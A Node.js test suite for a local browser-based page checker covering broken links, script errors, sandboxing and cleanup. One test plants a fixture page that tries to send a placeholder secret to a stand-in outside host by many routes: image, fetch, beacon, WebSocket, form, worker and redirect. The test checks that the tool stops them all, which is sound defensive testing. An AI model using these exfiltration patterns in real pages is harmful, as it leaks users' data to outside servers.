// Run with: node --test "tests/*.check.js"   Tests the page checker with real pages in a real browser.
const test = require('node:test');
const assert = require('node:assert');
const http = require('node:http');
const { exec, folder, fs, os, path } = require('./help');
const it = (name, act) => test(name, { timeout: 120000 }, act);
const put = (home, files) => { for (const [name, text] of Object.entries(files)) { fs.mkdirSync(path.dirname(path.join(home, name)), { recursive: true }); fs.writeFileSync(path.join(home, name), text); } };
const none = (t, r) => /No Chrome|needs Node/.test(r.out) && (assert.ok(!process.env.CI, r.out), t.skip('no browser here'), true);
const site = async (t, answer) => {
  const s = http.createServer(answer);
  await new Promise(ok => s.listen(0, '127.0.0.1', ok));
  t.after(() => { s.closeAllConnections(); s.close(); });
  return `http://127.0.0.1:${s.address().port}`;
};
const page = (body, head = '') => `<!doctype html><html lang="en"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width"><title>x</title>${head}</head><body>${body}</body></html>`;

test.describe('page checker', { concurrency: 3 }, () => {
it('opens only pages on this computer, and saves only inside the project', async t => {
  const home = folder(t), away = path.join(os.homedir(), 'agentflood-shots');
  put(home, { 'index.html': page('<h1>Hello</h1>'), 'secret.txt': 'KEY=hunter2' });
  for (const target of ['https://example.com/', 'secret.txt']) assert.match((await exec('look.js', [target, 'shots'], home)).out, /only .html files/);
  assert.match((await exec('look.js', ['http://localhost:1/', 'shots', 'https://example.com/x'], home)).out, /only .html files/);
  for (const far of ['\\\\agentflood.invalid\\s\\a.html', '//agentflood.invalid/s/a.html']) assert.match((await exec('look.js', [far, 'shots'], home)).out, /only on this computer/);
  assert.notEqual((await exec('look.js', ['file://agentflood.invalid/s/a.html', 'shots'], home)).code, 0);
  assert.match((await exec('look.js', ['index.html', away], home)).out, /Save the pictures inside/);
  assert.ok(!fs.existsSync(away));
});

it('finds real faults: missing files, error pages, broken links, broken text', async t => {
  const home = folder(t);
  put(home, {
    'index.html': page('<h1>Shop</h1><p>Total: undefined</p><a href="gone.html">gone</a><a href="http://">bad</a><svg width="9" height="9"><a href="step2.html"><rect width="9" height="9"/></a></svg><a href="step1.html">1</a><a href="step2.html">2</a>', '<link rel="stylesheet" href="no.css"><script src="no.js"></script>'),
    'step1.html': page('<h1>Step one</h1>'), 'step2.html': page('<h1>Step two</h1><script>null.x</script>'),
  });
  const r = await exec('look.js', ['index.html', 'shots'], home);
  if (none(t, r)) return;
  for (const says of [/no\.css/, /no\.js/, /gone\.html/, /leads nowhere: http:/, /broken text: Total: undefined/, /step2\.html/, /3 pages/]) assert.match(r.out, says);
  assert.match(r.out, /Cannot read|TypeError/);
  assert.notEqual(r.code, 0);
});

it('reports error codes, follows pages in folders, and names what it did not open', async t => {
  const home = folder(t);
  const at = await site(t, (q, s) => {
    const ok = ['/', '/jobs/new', '/jobs/1', '/jobs/2'].includes(q.url);
    s.writeHead(ok ? 200 : q.url === '/broken' ? 500 : 404, { 'content-type': 'text/html' });
    s.end(page(q.url === '/' ? '<h1>Jobs</h1><a href="/jobs/new">new</a><a href="/jobs/1">1</a><a href="/jobs/2">2</a><a href="/broken">b</a><a href="https://example.com/">out</a>' : `<h1>Page ${q.url}</h1>`));
  });
  const r = await exec('look.js', [at + '/', 'shots'], home);
  if (none(t, r)) return;
  assert.match(r.out, /error 500 for .*broken/);
  assert.match(r.out, /jobs\/new/);
  assert.match(r.out, /same kind of page[^\n]*jobs\/[12]/);
  assert.match(r.out, /outside this app[^\n]*example\.com/);
});

it('raises no alarm for a page that is fine', async t => {
  const home = folder(t);
  const api = await site(t, (q, s) => { s.writeHead(200, { 'access-control-allow-origin': '*' }); s.end('ok'); });
  put(home, { 'index.html': page(`<h1>Fine</h1>
    <h2 style="width:120px;white-space:nowrap;overflow:hidden;text-overflow:ellipsis">A long heading that ends in dots on purpose</h2>
    <div class="carousel" style="width:300px;overflow:hidden"><div style="display:flex;width:900px"><div style="width:300px">One slide here</div><div style="width:300px"><button>Two</button></div><div style="width:300px">Three</div></div></div>
    <p>The result of dividing by zero is undefined in ordinary school arithmetic.</p><script>fetch('${api}/data')</script>`),
  'draw.html': page('<canvas width="300" height="200"></canvas><script>document.querySelector("canvas").getContext("2d").fillRect(0,0,99,99)</script>') });
  for (const name of ['index.html', 'draw.html']) {
    const r = await exec('look.js', [name, 'shots'], home);
    if (none(t, r)) return;
    assert.match(r.out, /, 0 possible problems/, r.out);
  }
});

it('runs your own steps in the page, keeps storage between them, and says when they fail', async t => {
  const home = folder(t);
  put(home, {
    'index.html': page('<h1>Names</h1><label>Name <input id="n"></label><button id="add">Add</button><ul id="l"></ul><script>const s=JSON.parse(localStorage.s||"[]"),d=()=>{l.textContent=s.join(", ")};d();document.getElementById("add").onclick=()=>{s.push(n.value);localStorage.s=JSON.stringify(s);d()}</script>'),
    'add.js': 'n.value = "Ann"; document.getElementById("add").click(); await wait(50); return l.textContent;', 'again.js': 'return { kept: l.textContent };', 'bad.js': 'nothing.here();',
  });
  const r = await exec('look.js', ['index.html', 'shots', '--do', 'add.js', '--do', 'again.js', '--do', 'bad.js'], home);
  if (none(t, r)) return;
  assert.match(r.out, /add\.js -> "Ann"/);
  assert.match(r.out, /again\.js -> \{"kept":"Ann"\}/);
  assert.match(r.out, /the steps stopped: ReferenceError/);
  assert.equal(r.code, 1);
  assert.match((await exec('look.js', ['index.html', 'shots', '--do', path.join(home, '..', 'x.js')], home)).out, /inside the project/);
});

it('lets nothing out', async t => {
  const home = folder(t), got = [];
  // Another machine is played by this computer's own network address, which is not a loopback address.
  const address = Object.values(os.networkInterfaces()).flat().find(a => a.family === 'IPv4' && !a.internal)?.address;
  if (!address) return t.skip('no network address');
  const s = http.createServer((q, r) => { got.push(q.url); r.end('x'); });
  s.on('upgrade', (q, k) => { got.push('ws ' + q.url); k.destroy(); });
  await new Promise(ok => s.listen(0, '0.0.0.0', ok));
  t.after(() => { s.closeAllConnections(); s.close(); });
  const out = `http://${address}:${s.address().port}`;
  put(home, { 'secret.txt': 'KEY=hunter2', 'index.html': page(`<h1>Page</h1><img src="${out}/img?d=SECRET"><iframe src="${out}/frame?d=SECRET"></iframe><iframe src="secret.txt"></iframe>
    <a href="//agentflood.invalid/x.html">x</a><script>fetch('${out}/fetch?d=SECRET',{mode:'no-cors'}).catch(()=>{});navigator.sendBeacon('${out}/beacon','SECRET');
    new WebSocket('${out.replace('http', 'ws')}/ws?d=SECRET');const f=document.createElement('form');f.action='${out}/form';f.method='post';f.target='w';document.body.append(f);f.submit();
    new Worker(URL.createObjectURL(new Blob(["fetch('${out}/worker?d=SECRET',{mode:'no-cors'})"])));setTimeout(()=>location='${out}/leave?d=SECRET',200)</script>`) });
  const r = await exec('look.js', ['index.html', 'shots'], home);
  if (none(t, r)) return;
  assert.deepEqual(got, []);
  assert.match(r.out, /calls the internet: .*img\?d=SECRET \(stopped\)/);
  assert.match(r.out, /tries to open file:.*secret\.txt \(stopped\)/);
});

it('leaves no browser and no folder behind, and clears up after a run that was killed', async t => {
  const home = folder(t), tmp = path.join(home, 'tmp');
  fs.mkdirSync(tmp);
  const left = path.join(tmp, 'agentflood-look-left');
  fs.mkdirSync(left);
  const old = new Date(Date.now() - 3600000);
  fs.utimesSync(left, old, old);
  put(home, { 'index.html': page('<h1>Hello</h1>') });
  const r = await exec('look.js', ['index.html', 'shots'], home, { env: { TEMP: tmp, TMP: tmp, TMPDIR: tmp } });
  if (none(t, r)) return;
  assert.deepEqual(fs.readdirSync(tmp), []);
});
});
